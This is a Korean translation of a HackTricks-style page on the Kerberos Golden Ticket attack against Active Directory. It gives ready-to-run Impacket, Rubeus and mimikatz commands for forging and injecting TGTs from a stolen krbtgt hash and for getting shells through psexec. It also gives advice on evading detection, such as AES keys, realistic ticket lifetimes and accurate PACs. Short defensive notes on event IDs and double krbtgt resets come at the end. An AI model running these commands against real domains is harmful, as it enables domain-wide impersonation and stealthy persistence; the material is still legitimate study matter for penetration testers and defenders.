# <span class="translation-source-anchor" id="golden-ticket"></span>골든 티켓

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="golden-ticket-1"></span>골든 티켓

**골든 티켓** 공격은 **Active Directory(AD) krbtgt 계정의 NTLM 해시**를 사용해 **임의의 사용자로 가장하는 유효한 티켓 부여 티켓(TGT)을 생성**하는 공격입니다. 이 기법은 가장한 사용자로 도메인 내 **모든 서비스나 머신에 액세스할 수 있게 해** 특히 유용합니다. **krbtgt 계정의 자격 증명은 자동으로 업데이트되지 않는다**는 점을 기억해야 합니다.<sup>[[1]](#references)</sup>

krbtgt 계정의 **NTLM 해시를 획득**하는 데는 여러 방법을 사용할 수 있습니다. 도메인 내 임의의 도메인 컨트롤러(DC)에 있는 **로컬 보안 기관 하위 시스템 서비스(LSASS) 프로세스** 또는 **NT 디렉터리 서비스(NTDS.dit) 파일**에서 추출할 수 있습니다. 또한, **DCsync 공격을 실행**하는 것도 이 NTLM 해시를 획득하는 방법입니다. Mimikatz의 **lsadump::dcsync 모듈**이나 Impacket의 **secretsdump.py 스크립트** 같은 도구를 사용해 실행할 수 있습니다. 이 작업을 수행하려면 일반적으로 **도메인 관리자 권한이나 이에 준하는 액세스 수준이 필요하다**는 점을 강조할 필요가 있습니다.<sup>[[2]](#references)</sup>

NTLM 해시도 이 목적에 사용할 수 있지만, 운영 보안을 위해 **티켓을 위조할 때는 AES(Advanced Encryption Standard) Kerberos 키(AES128 및 AES256)를 사용하는 것이** **강력히 권장됩니다** . 이는 최신 도메인에서 더욱 중요합니다. **RC4 사용이 단계적으로 중단되고 있으며** , Kerberos 원격 분석에서 훨씬 더 두드러지기 때문입니다.<sup>[[5]](#references)</sup>

```bash:From Linux
python ticketer.py -nthash 25b2076cda3bfd6209161a6c78a69c1c -domain-sid S-1-5-21-1339291983-1349129144-367733775 -domain jurassic.park stegosaurus
export KRB5CCNAME=/root/impacket-examples/stegosaurus.ccache
python psexec.py jurassic.park/stegosaurus@lab-wdc02.jurassic.park -k -no-pass
```

```bash:From Windows
# Rubeus
## The /ldap command will get the details from the LDAP (so you don't need to put the SID)
## The /printcmd option will print the complete command if later you want to generate a token offline
.\Rubeus.exe golden /rc4:<krbtgt_hash> /domain:<child_domain> /sid:<child_domain_sid> /sids:<parent_domain_sid>-519 /user:Administrator /ptt /ldap /nowrap /printcmd

# Example
.\Rubeus.exe golden /rc4:25b2076cda3bfd6209161a6c78a69c1c /domain:jurassic.park /sid:S-1-5-21-1339291983-1349129144-367733775 /user:stegosaurus /ptt /ldap /nowrap

#mimikatz
kerberos::golden /User:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /id:500 /groups:512 /startoffset:0 /endin:600 /renewmax:10080 /ptt
.\Rubeus.exe ptt /ticket:ticket.kirbi
klist #List tickets in memory

# Example using aes key
kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /aes256:430b2fdb13cc820d73ecf123dddd4c9d76425d4c2156b89ac551efb9d591a439 /ticket:golden.kirbi
```

### <span class="translation-source-anchor" id="modern-ticket-crafting-notes"></span>최신 티켓 제작 참고 사항

가능하면 **먼저 LDAP와 SYSVOL을 조회**한 다음, 값을 직접 만들어 내는 대신 실제 도메인 정책 및 사용자 PAC 값을 사용해 티켓을 위조하세요:<sup>[[4]](#references)</sup>

```bash
Rubeus.exe golden /aes256:<krbtgt_aes256> /user:<username> /ldap /printcmd /nowrap
```

- `/ldap`는 보다 현실적인 PAC를 구성하는 데 필요한 사용자, 그룹, NetBIOS 및 정책 데이터를 DC에 요청합니다.
- `/printcmd`는 조회된 PAC 필드가 포함된 오프라인 명령줄을 출력합니다. 나중에 LDAP에 다시 접근하지 않고 동일한 티켓을 위조하려는 경우 유용합니다.
- `/extendedupndns`는 `UpnDns`과 계정 SID가 포함된 최신 `samAccountName` PAC 요소를 추가합니다.
- `/oldpac`는 최신 `Requestor` 및 `Attributes` PAC 버퍼를 제거합니다. 이는 기본적인 공격 기법으로 사용하기보다는 이전 환경과의 호환성을 테스트할 때 주로 유용합니다.

Linux에서는 최근 버전의 Impacket도 최신 PAC 구조를 추가하고 현실적인 유효 기간을 설정하는 기능을 지원합니다:

```bash
python3 ticketer.py -aesKey <krbtgt_aes256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -user-id 500 -groups 512,513,518,519 -duration 10 \
  -extra-pac administrator
```

- `-duration`의 단위는 **시간**입니다. 기본값은 **10년**으로, 탐지될 가능성이 높습니다.
- `-extra-pac`는 최신 `UPN_DNS` PAC 정보를 추가합니다.
- `-old-pac`는 레거시 PAC 레이아웃을 강제로 사용합니다.
- PAC에 추가 SID가 필요한 경우(예: [SID-History Injection](sid-history-injection.md)에서 다루는 자식 도메인에서 부모 도메인으로의 권한 상승 시나리오) `-extra-sid`를 사용할 수 있습니다.

**골든 티켓을 주입한** **후에는** 공유 파일 **(C$)** 에 액세스하고 서비스를 실행하거나 WMI를 사용할 수 있으므로, **psexec** 또는 **wmiexec**을 사용해 셸을 획득할 수 있습니다(winrm을 통해서는 셸을 얻을 수 없는 것 같습니다).

### <span class="translation-source-anchor" id="bypassing-common-detections"></span>일반적인 탐지 우회

골든 티켓을 탐지하는 가장 일반적인 방법은 네트워크에서 **Kerberos 트래픽을 검사**하는 것입니다. 기본적으로 Mimikatz는 **TGT에 10년의 유효 기간을 설정**하므로, 해당 TGT로 후속 TGS 요청을 할 때 이상 징후로 드러납니다.

`Lifetime : 3/11/2021 12:39:57 PM ; 3/9/2031 12:39:57 PM ; 3/9/2031 12:39:57 PM`

`/startoffset`, `/endin`, `/renewmax` 매개변수를 사용해 시작 오프셋, 지속 시간, 최대 갱신 횟수를 제어할 수 있습니다(모두 분 단위).

```
Get-DomainPolicy | select -expand KerberosPolicy
```

안타깝게도 TGT의 유효 기간은 4769 이벤트에 기록되지 않으므로, Windows 이벤트 로그에서 이 정보를 찾을 수 없습니다. 하지만 **이전에 4768 이벤트가 없는데 4769 이벤트가 발생하는 경우**를 연관 지어 볼 수 있습니다. **TGT 없이는 TGS를 요청할 수 없으며**, TGT가 발급된 기록이 없다면 오프라인에서 위조되었다고 추론할 수 있습니다.

**최신 Windows 빌드**에서는 이벤트 ID **4768**과 **4769**에 훨씬 더 상세한 **암호화 유형 원격 분석 데이터**도 표시됩니다. `krbtgt`, 클라이언트 및 서비스가 이미 AES 키를 보유한 도메인에서는 **RC4(`0x17`)** 를 사용하는 위조 TGT/TGS를 몇 년 전보다 훨씬 쉽게 탐지할 수 있습니다. 이것은 **AES 기반 골든 티켓**을 선호하고 도메인의 일반적인 Kerberos 정책을 최대한 따르는 것이 좋은 또 하나의 이유입니다.

또 다른 OPSEC 문제는 **PAC의 정확성**입니다. 존재할 수 없는 그룹 멤버십, 최신 PAC 버퍼의 누락, LDAP와 일치하지 않는 계정 메타데이터가 포함된 티켓은 방어자가 PAC 내용을 AD 데이터와 대조해 검증하면 더 쉽게 탐지됩니다. DC에서 실제로 발급된 것처럼 보이는 TGT가 필요하다면 다음을 살펴보세요:

{{#ref}}
diamond-ticket.md
{{#endref}}

지속성에는 **환경에 따른 한계**도 있습니다. `krbtgt` 계정은 **비밀번호 기록을 2개 유지**하므로, 이전 키로 서명된 위조 TGT는 **첫 번째** `krbtgt` 재설정 후에도 유효할 수 있습니다. 따라서 방어자는 **`krbtgt`를 두 번 재설정**하고 재설정 사이에 도메인의 최대 티켓 유효 기간 이상 기다려 골든 티켓을 무효화합니다.<sup>[[3]](#references)</sup>

**이 탐지 검사를 우회하려면** 다이아몬드 티켓을 확인하세요.

### <span class="translation-source-anchor" id="mitigation"></span>완화

- 4624: 계정 로그온
- 4672: 관리자 로그온
- `Get-WinEvent -FilterHashtable @{Logname='Security';ID=4672} -MaxEvents 1 | Format-List –Property`

방어자가 사용할 수 있는 다른 간단한 방법으로는 기본 도메인 관리자 계정과 같은 민감한 사용자의 4769 이벤트에 대해 **경고를 설정**하고, 일반적으로 AES 티켓을 발급하는 도메인에서 **`krbtgt`에 대한 RC4 사용을 경고**하도록 설정하는 것이 있습니다.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Kerberos (II): Kerberos 공격 방법](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [Kerberos: 골든 티켓](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-golden-tickets)
- [3] [AD 포리스트 복구 - krbtgt 비밀번호 재설정 | Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-the-krbtgt-password)
- [4] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [5] [Microsoft – 서비스 계정 티켓 발급 시 Kerberos KDC의 RC4 사용 관리 방법(CVE-2026-20833)](https://support.microsoft.com/en-us/topic/how-to-manage-kerberos-kdc-usage-of-rc4-for-service-account-ticket-issuance-changes-related-to-cve-2026-20833-1ebcda33-720a-4da8-93c1-b0496e1910dc)

{{#include ../../banners/hacktricks-training.md}}
